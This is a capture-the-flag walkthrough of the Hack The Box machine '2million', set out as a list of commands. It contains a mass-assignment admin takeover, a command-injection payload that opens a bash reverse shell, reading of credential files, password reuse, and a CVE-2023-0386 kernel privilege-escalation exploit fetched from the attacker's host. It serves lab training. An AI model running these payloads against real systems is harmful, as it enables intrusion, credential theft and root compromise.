# 2million.htb — commands, start to finish

```fish
set IP 10.129.229.66          # box IP
set LHOST (ip -4 addr show tun0 | grep -oP 'inet \K[0-9.]+')  # your tun0 IP, auto-detected
echo "LHOST=$LHOST"      # sanity-check: must print your HTB VPN IP, never empty
echo "$IP 2million.htb" | sudo tee -a /etc/hosts
```

## 1. Recon

```fish
# Full TCP port + service scan
nmap -sV -p- 2million.htb

# SSH auth methods
nmap -p22 --script ssh-auth-methods 2million.htb

# HTTP headers: server, redirects, vhost requirement
curl -s -D - -o /dev/null http://2million.htb/

# Any known exploits for the detected versions
searchsploit OpenSSH 8.9
```

## 2. Content discovery

```fish
# Directory/file scan, drop the /404 catch-all (301)
feroxbuster -u http://2million.htb -C 301

# The invite flow is client-driven
curl -s http://2million.htb/js/inviteapi.min.js

# It is packed
curl -s http://2million.htb/js/inviteapi.min.js | sed 's/\beval\b/console.log/' | node
# -> reveals /api/v1/invite/verify and /api/v1/invite/how/to/generate
```

## 3. Invite code + account

```fish
# Ask the API how to make a code (answer is ROT13-encoded)
curl -s -X POST http://2million.htb/api/v1/invite/how/to/generate | tr 'A-Za-z' 'N-ZA-Mn-za-m'

# Generate a fresh code and decode it (base64)
set CODE (curl -s -X POST http://2million.htb/api/v1/invite/generate | grep -oP '"code":"\K[^"]+' | base64 -d); echo "$CODE"

# Register with that code
curl -s -X POST http://2million.htb/api/v1/user/register \
  -d "code=$CODE&username=pwn&email=pwn@pwn.htb&password=Pwn12345&password_confirmation=Pwn12345"

# Log in (login is by EMAIL) and save the session cookie
curl -s -c cookies.txt -X POST http://2million.htb/api/v1/user/login \
  -d "email=pwn@pwn.htb&password=Pwn12345"
```

## 4. Map the API

```fish
# The API documents itself once you have a session (was 401 as anon)
curl -s -b cookies.txt http://2million.htb/api/v1 | jq

# Confirm our own privilege level
curl -s -b cookies.txt http://2million.htb/api/v1/user/auth

# Are we admin yet?
curl -s -b cookies.txt http://2million.htb/api/v1/admin/auth
```

## 5. Become web-admin (mass-assignment)

```fish
# settings/update skips the role check
curl -s -X PUT -b cookies.txt http://2million.htb/api/v1/admin/settings/update \
  -H 'Content-Type: application/json' -d '{"email":"pwn@pwn.htb","is_admin":1}'

# Verify: admin/auth now true
curl -s -b cookies.txt http://2million.htb/api/v1/admin/auth
```

## 6. RCE on admin/vpn/generate

```fish
# The admin VPN route puts username into a shell command. Prove it with a time oracle (~8s)
time curl -s -X POST -b cookies.txt http://2million.htb/api/v1/admin/vpn/generate \
  -H 'Content-Type: application/json' -d '{"username":"x;sleep 8"}'

# Start a listener
nc -lvnp 9001

curl -s -X POST -b cookies.txt http://2million.htb/api/v1/admin/vpn/generate \
  -H 'Content-Type: application/json' \
  -d "{\"username\":\"x;bash -c 'bash -i >& /dev/tcp/$LHOST/9001 0>&1' &\"}"
```

## 7. Enumerate as www-data (in the reverse shell)

```bash
id; hostname; uname -a

# Web app config — database credentials live here
cat /var/www/html/.env

ls -la /home /home/admin
```

## 8. user.txt (password reuse)

```bash
# The DB password from .env is also admin's unix password.
echo 'SuperDuperPass123' | su - admin -c 'id; cat /home/admin/user.txt'

# Step 9 needs an INTERACTIVE admin shell
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm

# Su WITH a tty.
su - admin
# password: SuperDuperPass123
```

## 9. root.txt — CVE-2023-0386 (OverlayFS)

```bash
# The mail with a hint
cat /var/mail/admin

# Kernel is pre-5.15.90 -> vulnerable
uname -r
```

Fetch and build the PoC:

```fish
git clone https://github.com/xkaneiki/CVE-2023-0386 && cd CVE-2023-0386
docker run --rm -v "$PWD:/src" ubuntu:22.04 bash -c \
  'apt-get update -qq && apt-get install -y -qq gcc make libfuse-dev libcap-dev && cd /src && make'
python3 -m http.server 8000 --bind "$LHOST"
```

```bash
# Substitute VPN IP for LHOST:
cd /tmp && mkdir -p cve/ovlcap/lower && cd cve
curl -s http://LHOST:8000/fuse -o fuse; curl -s http://LHOST:8000/exp -o exp; curl -s http://LHOST:8000/gc -o gc
chmod +x fuse exp gc
./fuse ./ovlcap/lower ./gc &
sleep 3; ./exp
cat /root/root.txt
```
